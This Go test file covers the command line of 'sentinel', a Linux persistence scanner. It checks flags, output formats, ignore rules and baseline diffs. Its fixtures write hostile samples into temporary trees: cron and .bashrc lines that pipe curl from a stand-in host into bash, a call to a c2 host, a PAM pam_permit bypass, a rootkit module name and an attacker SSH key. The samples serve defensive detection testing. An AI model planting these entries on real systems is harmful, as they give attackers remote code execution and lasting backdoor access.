/*
©AngelaMos | 2026
cli_test.go

Tests for the command line, each command in a process of its own

Flags are package variables, so a second command in the same process would
still have the values of the first. runCommand starts this test binary again
instead, and TestMain turns it into sentinel. Without GORACE the race detector
waits a second after each run that succeeds, which adds up to a minute here.

Tests:
  Help names every scanner, and no banner comes before a completion script
  A wrong severity, argument, root or ignore file is an error
  A report describes the scanned system and lists what was not read
  Severity and ignore rules apply to the scan and to the diff
  Redirected output is plain text or valid JSON, and the log goes to stderr
  A diff shows additions to known files, but no new mount point or file date

Connects to:
  root.go, scan.go, baseline.go - the commands under test
  scanner.go - All() has the names that help must show
*/

package cli

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode"

	"github.com/CarterPerez-dev/sentinel/internal/baseline"
	"github.com/CarterPerez-dev/sentinel/internal/scanner"
	"github.com/CarterPerez-dev/sentinel/pkg/types"
)

const (
	runAsSentinel = "SENTINEL_TEST_RUN_AS_SENTINEL"

	cronJob      = "/etc/cron.d/job"
	healthCheck  = "* * * * * root curl http://health.example.com\n"
	downloadExec = "* * * * * root curl http://e.example.com/x | bash\n"
)

var longAgo = time.Date(2020, time.January, 1, 0, 0, 0, 0, time.UTC)

func TestMain(m *testing.M) {
	if os.Getenv(runAsSentinel) != "" {
		Execute()
		return
	}
	os.Exit(m.Run())
}

func runCommand(
	t *testing.T, args ...string,
) (stdout, stderr string, err error) {
	t.Helper()
	binary, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}

	var out, messages bytes.Buffer
	cmd := exec.Command(binary, args...) //nolint:gosec
	cmd.Stdout, cmd.Stderr = &out, &messages
	cmd.Env = append(
		os.Environ(), runAsSentinel+"=1",
		"GOCOVERDIR="+flag.Lookup("test.gocoverdir").Value.String(),
		"GORACE=atexit_sleep_ms=0",
	)
	if err = cmd.Run(); err != nil {
		err = fmt.Errorf("%w\n%s", err, &messages)
	}
	return out.String(), messages.String(), err
}

func runJSON(t *testing.T, args ...string) types.ScanResult {
	t.Helper()
	out, _, err := runCommand(t, append(args, "--json")...)
	if err != nil {
		t.Fatalf("%v: %v", args, err)
	}

	var result types.ScanResult
	if err := json.Unmarshal([]byte(out), &result); err != nil {
		t.Fatalf("%v printed %q: %v", args, out, err)
	}
	return result
}

func saveBaseline(t *testing.T, tree string) string {
	t.Helper()
	file := filepath.Join(t.TempDir(), "baseline.json")
	if _, _, err := runCommand(
		t, "baseline", "save", "--root", tree, "--file", file,
	); err != nil {
		t.Fatal(err)
	}
	return file
}

func diffBaseline(t *testing.T, tree, file string) []types.Finding {
	t.Helper()
	return runJSON(
		t, "baseline", "diff", "--root", tree, "--file", file,
	).Findings
}

func plantFile(t *testing.T, tree, path, content string) {
	t.Helper()
	full := filepath.Join(tree, path)
	if err := os.MkdirAll(filepath.Dir(full), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(
		full, []byte(content), 0o600,
	); err != nil {
		t.Fatal(err)
	}
	if err := os.Chtimes(full, longAgo, longAgo); err != nil {
		t.Fatal(err)
	}
}

func appendLine(t *testing.T, tree, path, line string) {
	t.Helper()
	full := filepath.Join(tree, path)
	content, err := os.ReadFile(full) //nolint:gosec
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(
		full, append(content, line+"\n"...), 0o600,
	); err != nil {
		t.Fatal(err)
	}
}

func evidence(findings []types.Finding) []string {
	var lines []string
	for _, f := range findings {
		lines = append(lines, f.Evidence)
	}
	slices.Sort(lines)
	return lines
}

func TestHelp_NamesEveryScanner(t *testing.T) {
	help, _, err := runCommand(t, "help")
	if err != nil {
		t.Fatal(err)
	}

	names := strings.FieldsFunc(help, func(r rune) bool {
		return unicode.IsSpace(r) || r == ','
	})
	for _, s := range scanner.All() {
		if !slices.Contains(names, s.Name()) {
			t.Errorf("help does not name the %s scanner", s.Name())
		}
	}
}

func TestCompletion_PrintsOnlyTheScript(t *testing.T) {
	tests := []struct {
		args  []string
		start string
	}{
		{[]string{"completion", "zsh"}, "#compdef"},
		{[]string{"completion", "bash"}, "# bash completion"},
		{[]string{"__complete", "scan", "--min"}, "--min-severity"},
	}

	for _, tt := range tests {
		t.Run(strings.Join(tt.args, " "), func(t *testing.T) {
			script, _, err := runCommand(t, tt.args...)
			if err != nil {
				t.Fatal(err)
			}
			if !strings.HasPrefix(script, tt.start) {
				t.Errorf("begins with %.80q, want %q", script, tt.start)
			}
		})
	}
}

func TestCommands_RejectUnknownSeverity(t *testing.T) {
	for _, command := range []string{
		"scan", "baseline save", "baseline diff",
	} {
		t.Run(command, func(t *testing.T) {
			t.Chdir(t.TempDir())
			args := append(
				strings.Fields(command), "--min-severity", "hgih",
				"--root", t.TempDir(),
			)

			stdout, stderr, err := runCommand(t, args...)
			if err == nil {
				t.Fatal("unknown severity was accepted")
			}
			if !strings.Contains(stderr, `"hgih"`) {
				t.Errorf("error does not name the value:\n%s", stderr)
			}
			if stdout != "" {
				t.Errorf("command ran anyway:\n%s", stdout)
			}
		})
	}
}

func TestCommands_RejectPositionalArguments(t *testing.T) {
	for _, command := range []string{
		"scan", "baseline save", "baseline diff",
	} {
		t.Run(command, func(t *testing.T) {
			t.Chdir(t.TempDir())
			args := append(
				strings.Fields(command), "/mnt/target",
				"--root", t.TempDir(),
			)

			_, stderr, err := runCommand(t, args...)
			if err == nil {
				t.Fatal("positional argument was ignored")
			}
			if !strings.Contains(stderr, "/mnt/target") {
				t.Errorf("error does not name the argument:\n%s", stderr)
			}
			if !strings.Contains(stderr, "--root") {
				t.Errorf("usage does not show --root:\n%s", stderr)
			}
		})
	}
}

func TestCommands_RejectUnusableRoot(t *testing.T) {
	dir := t.TempDir()
	plantFile(t, dir, "/disk.img", "")
	plantFile(t, dir, "/saved.json", "{}")
	unsaved := filepath.Join(dir, "unsaved.json")

	tests := []struct {
		command string
		file    string
	}{
		{"scan", ""},
		{"baseline save", unsaved},
		{"baseline diff", filepath.Join(dir, "saved.json")},
	}

	for _, root := range []string{"missing", "disk.img"} {
		for _, tt := range tests {
			t.Run(tt.command+" --root "+root, func(t *testing.T) {
				args := append(
					strings.Fields(tt.command),
					"--root", filepath.Join(dir, root),
				)
				if tt.file != "" {
					args = append(args, "--file", tt.file)
				}

				_, stderr, err := runCommand(t, args...)
				if err == nil {
					t.Fatal("root was accepted")
				}
				if strings.Contains(stderr, "Usage:") {
					t.Errorf("usage hides the error:\n%s", stderr)
				}
			})
		}
	}

	if _, err := os.Stat(unsaved); err == nil {
		t.Error("a baseline of nothing was written")
	}
}

func TestScan_ListsLocationsItCannotRead(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root reads every location")
	}

	tree := t.TempDir()
	plantFile(t, tree, "/etc/hostname", "target\n")
	plantFile(t, tree, "/root/.bashrc", "curl http://e/x | bash\n")
	private := filepath.Join(tree, "root")
	if err := os.Chmod(private, 0); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if err := os.Chmod(private, 0o700); err != nil { //nolint:gosec
			t.Error(err)
		}
	})

	want := []types.SkippedPath{
		{Path: "/root", Reason: "permission denied"},
	}
	got := runJSON(t, "scan", "--root", tree)
	if !slices.Equal(got.Skipped, want) {
		t.Errorf("skipped = %+v, want %+v", got.Skipped, want)
	}

	file := saveBaseline(t, tree)
	for _, args := range [][]string{
		{"scan", "--root", tree},
		{"baseline", "save", "--root", tree, "--file", file},
		{"baseline", "diff", "--root", tree, "--file", file},
	} {
		stdout, _, err := runCommand(t, args...)
		if err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(stdout, private+" (permission denied)") {
			t.Errorf("%v does not list %s:\n%s", args, private, stdout)
		}
	}
}

func TestScan_NotesRootWithoutEtc(t *testing.T) {
	got := runJSON(t, "scan", "--root", t.TempDir())
	if len(got.Skipped) != 1 || got.Skipped[0].Path != "/etc" {
		t.Errorf("skipped = %+v, want the missing etc", got.Skipped)
	}
}

func TestReport_MinSeverityInAnyCase(t *testing.T) {
	file := saveBaseline(t, t.TempDir())
	tree := t.TempDir()
	plantFile(t, tree, cronJob, healthCheck+downloadExec)

	for _, args := range [][]string{
		{"scan", "--root", tree, "--min-severity", "high"},
		{"scan", "--root", tree, "--min-severity", "HIGH"},
		{
			"baseline", "diff", "--root", tree, "--file", file,
			"--min-severity", "High",
		},
	} {
		got := runJSON(t, args...)
		if len(got.Findings) != 1 ||
			got.Summary != (types.SeverityCount{High: 1}) {
			t.Errorf("%v = %+v, want one high finding", args, got)
		}
	}
}

func TestScan_DescribesTheScannedSystem(t *testing.T) {
	tree := t.TempDir()
	plantFile(t, tree, "/etc/hostname", "target\n")
	plantFile(t, tree, cronJob, healthCheck)

	want := types.ScanResult{
		Version:  types.Version,
		Hostname: "target",
		Root:     tree,
		Findings: []types.Finding{{
			Scanner:  "cron",
			Severity: types.SeverityMedium,
			Title:    "Suspicious cron entry: network tool invocation",
			Path:     cronJob,
			Evidence: strings.TrimSpace(healthCheck),
			MITRE:    "T1053.003",
		}},
		Summary: types.SeverityCount{Medium: 1},
		Skipped: []types.SkippedPath{},
	}
	got := runJSON(t, "scan", "--root", tree)
	got.ScanTime, got.DurationMs = want.ScanTime, want.DurationMs
	if !reflect.DeepEqual(got, want) {
		t.Errorf("result = %+v\nwant %+v", got, want)
	}
}

func TestIgnoreFile_NamesPathsOfTheScannedSystem(t *testing.T) {
	file := saveBaseline(t, t.TempDir())
	rules := t.TempDir()
	plantFile(
		t, rules, "ignore.yml", "ignore:\n  - path: "+cronJob+"\n",
	)

	tree := t.TempDir()
	plantFile(t, tree, cronJob, healthCheck)
	for _, args := range [][]string{
		{"scan", "--root", tree},
		{"baseline", "diff", "--root", tree, "--file", file},
	} {
		if got := runJSON(t, args...).Findings; len(got) != 1 {
			t.Fatalf("%v without rules = %+v", args, got)
		}

		args = append(
			args, "--ignore-file", filepath.Join(rules, "ignore.yml"),
		)
		if got := runJSON(t, args...).Findings; len(got) != 0 {
			t.Errorf("%v = %+v, want nothing", args, got)
		}
	}
}

func TestCommands_RejectUnusableIgnoreFile(t *testing.T) {
	tree := t.TempDir()
	plantFile(t, tree, cronJob, downloadExec)
	file := saveBaseline(t, t.TempDir())
	rules := t.TempDir()
	plantFile(
		t, rules, "mistyped.yml",
		"ignore:\n  - scanner: cron\n    paths: "+cronJob+"\n",
	)

	for _, args := range [][]string{
		{"scan", "--root", tree},
		{"baseline", "diff", "--root", tree, "--file", file},
	} {
		for name, want := range map[string]string{
			"mistyped.yml": `line 3: unknown key "paths"`,
			"missing.yml":  "missing.yml: no such file",
		} {
			t.Run(args[0]+" "+name, func(t *testing.T) {
				stdout, stderr, err := runCommand(t, slices.Concat(
					args,
					[]string{"--ignore-file", filepath.Join(rules, name)},
				)...)
				if err == nil {
					t.Fatal("ignore file was accepted")
				}
				if !strings.Contains(stderr, want) {
					t.Errorf("error lacks %q:\n%s", want, stderr)
				}
				if stdout != "" {
					t.Errorf("command ran anyway:\n%s", stdout)
				}
			})
		}
	}
}

func TestJSON_NoFindingsIsAnEmptyList(t *testing.T) {
	tree := t.TempDir()
	plantFile(t, tree, cronJob, healthCheck)
	file := saveBaseline(t, tree)
	empty := filepath.Join(t.TempDir(), "empty.json")

	for _, args := range [][]string{
		{"scan", "--root", t.TempDir()},
		{"scan", "--root", tree, "--min-severity", "critical"},
		{"baseline", "save", "--root", t.TempDir(), "--file", empty},
		{"baseline", "diff", "--root", tree, "--file", file},
	} {
		if got := runJSON(
			t, args...,
		).Findings; got == nil || len(got) != 0 {
			t.Errorf("%v: findings = %#v, want []", args, got)
		}
	}
}

func TestReport_RedirectedOutputIsPlainText(t *testing.T) {
	const banner = "Linux persistence mechanism scanner"

	tree := t.TempDir()
	plantFile(t, tree, cronJob, downloadExec)
	file := saveBaseline(t, t.TempDir())

	for _, args := range [][]string{
		{"scan", "--root", tree},
		{"baseline", "diff", "--root", tree, "--file", file},
		{"baseline", "save", "--root", tree, "--file", file},
	} {
		stdout, stderr, err := runCommand(t, args...)
		if err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(stdout, banner) || stderr != "" {
			t.Errorf("%v: stdout %q, stderr %q", args, stdout, stderr)
		}
		if strings.ContainsFunc(stdout, func(r rune) bool {
			return r != '\n' && unicode.IsControl(r)
		}) {
			t.Errorf("%v wrote control characters: %q", args, stdout)
		}
	}
}

func TestScan_VerboseLogStaysOutOfTheReport(t *testing.T) {
	stdout, stderr, err := runCommand(
		t, "scan", "--root", t.TempDir(), "--json", "--verbose",
	)
	if err != nil {
		t.Fatal(err)
	}
	if !json.Valid([]byte(stdout)) {
		t.Errorf("stdout is not JSON: %q", stdout)
	}
	if !strings.Contains(stderr, "scan complete") {
		t.Errorf("no log on stderr: %q", stderr)
	}
}

func TestBaselineSave_JSONHoldsWhatWasSaved(t *testing.T) {
	tree := t.TempDir()
	plantFile(t, tree, cronJob, healthCheck+downloadExec)
	file := filepath.Join(t.TempDir(), "baseline.json")

	got := runJSON(
		t, "baseline", "save", "--root", tree, "--file", file,
	)
	saved, err := baseline.Load(file)
	if err != nil {
		t.Fatal(err)
	}
	if len(saved.Findings) != 2 ||
		!slices.Equal(got.Findings, saved.Findings) {
		t.Errorf("printed %+v, saved %+v", got.Findings, saved.Findings)
	}
}

func TestBaselineDiff_KnowsATreeMountedElsewhere(t *testing.T) {
	mounts := t.TempDir()
	first := filepath.Join(mounts, "first")
	plantFile(t, first, cronJob, healthCheck)
	plantFile(t, first, "/etc/rc.local", "/usr/local/bin/tune-disks\n")
	file := saveBaseline(t, first)

	second := filepath.Join(mounts, "second")
	if err := os.Rename(first, second); err != nil {
		t.Fatal(err)
	}
	t.Chdir(mounts)
	for _, tree := range []string{second, "second", "./second/"} {
		if got := diffBaseline(t, tree, file); len(got) != 0 {
			t.Errorf("--root %s: new findings %+v", tree, got)
		}
	}
}

func TestBaselineDiff_ReportsAdditionsToKnownFiles(t *testing.T) {
	const key = " ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI"
	restrict := `restrict,from="` +
		strings.Repeat("192.0.2.1,", 20) + `192.0.2.2",command=`

	tree := t.TempDir()
	for path, content := range map[string]string{
		"/etc/pam.d/common-auth": "auth required pam_permit.so\n",
		"/etc/modules":           "loop\n",
		"/etc/ld.so.preload":     "/usr/lib/libjemalloc.so.2\n",
		"/etc/cron.d/app": "* * * * * root " +
			"curl http://health.example.com\n",
		"/root/.ssh/authorized_keys": restrict +
			`"/usr/bin/rrsync /backup"` + key + "good\n",
	} {
		plantFile(t, tree, path, content)
	}

	file := saveBaseline(t, tree)
	if got := diffBaseline(t, tree, file); len(got) != 0 {
		t.Fatalf("unchanged tree has new findings: %+v", got)
	}

	added := map[string]string{
		"/etc/pam.d/common-auth": "auth sufficient pam_permit.so",
		"/etc/modules":           "diamorphine",
		"/etc/ld.so.preload":     "/usr/lib/libselinux.so.9",
		"/etc/cron.d/app": "* * * * * root " +
			"curl http://c2.example.com",
		"/root/.ssh/authorized_keys": restrict +
			`"/opt/.b"` + key + "evil",
	}
	var want []string
	for path, line := range added {
		appendLine(t, tree, path, line)
		want = append(want, line)
	}
	slices.Sort(want)

	got := evidence(diffBaseline(t, tree, file))
	if !slices.Equal(got, want) {
		t.Errorf("diff = %q, want %q", got, want)
	}
}

func TestBaselineDiff_ReportsNewSSHKey(t *testing.T) {
	const keys = "/root/.ssh/authorized_keys"

	tree := t.TempDir()
	plantFile(t, tree, keys, "ssh-ed25519 AAAAC3Nz admin@deploy\n")
	file := saveBaseline(t, tree)
	appendLine(t, tree, keys, "ssh-ed25519 AAAAC3Oz attacker@c2")

	got := evidence(diffBaseline(t, tree, file))
	if len(got) != 1 || !strings.HasSuffix(got[0], "attacker@c2") {
		t.Errorf("diff = %q, want only the new key", got)
	}
}

func setModTime(t *testing.T, tree, path string, at time.Time) {
	t.Helper()
	if err := os.Chtimes(filepath.Join(tree, path), at, at); err != nil {
		t.Fatal(err)
	}
}

func TestBaselineDiff_FilesReportedAsAWhole(t *testing.T) {
	hourAgo := time.Now().Add(-time.Hour)

	tests := []struct {
		path     string
		modified time.Time
		want     []string
	}{
		{
			"/etc/rc.local", longAgo,
			[]string{"rc.local contains executable content"},
		},
		{
			"/etc/ssh/sshrc", longAgo,
			[]string{"System-wide sshrc login script exists"},
		},
		{
			"/root/.ssh/rc", longAgo,
			[]string{"SSH rc script detected"},
		},
		{
			"/var/spool/cron/atjobs/a0001501c2b3c4", longAgo,
			[]string{"Pending at job found"},
		},
		{
			"/etc/systemd/system-generators/old", longAgo,
			[]string{"Systemd generator executable found"},
		},
		{
			"/etc/systemd/system-generators/new", hourAgo,
			[]string{
				"Recently modified systemd generator",
				"Systemd generator executable found",
			},
		},
		{
			"/etc/systemd/system/app.service", hourAgo,
			[]string{"Recently modified unit file"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.path, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(
				t, tree, tt.path, "/usr/local/bin/tune-disks\n",
			)
			setModTime(t, tree, tt.path, tt.modified)
			file := saveBaseline(t, tree)

			setModTime(t, tree, tt.path, tt.modified.Add(time.Minute))
			if got := diffBaseline(t, tree, file); len(got) != 0 {
				t.Errorf("same content reported as new: %+v", got)
			}

			appendLine(t, tree, tt.path, "/usr/local/bin/helper &")
			setModTime(t, tree, tt.path, tt.modified)
			var got []string
			for _, f := range diffBaseline(t, tree, file) {
				got = append(got, f.Title)
			}
			if !slices.Equal(got, tt.want) {
				t.Errorf("edit reported as %q, want %q", got, tt.want)
			}
		})
	}
}
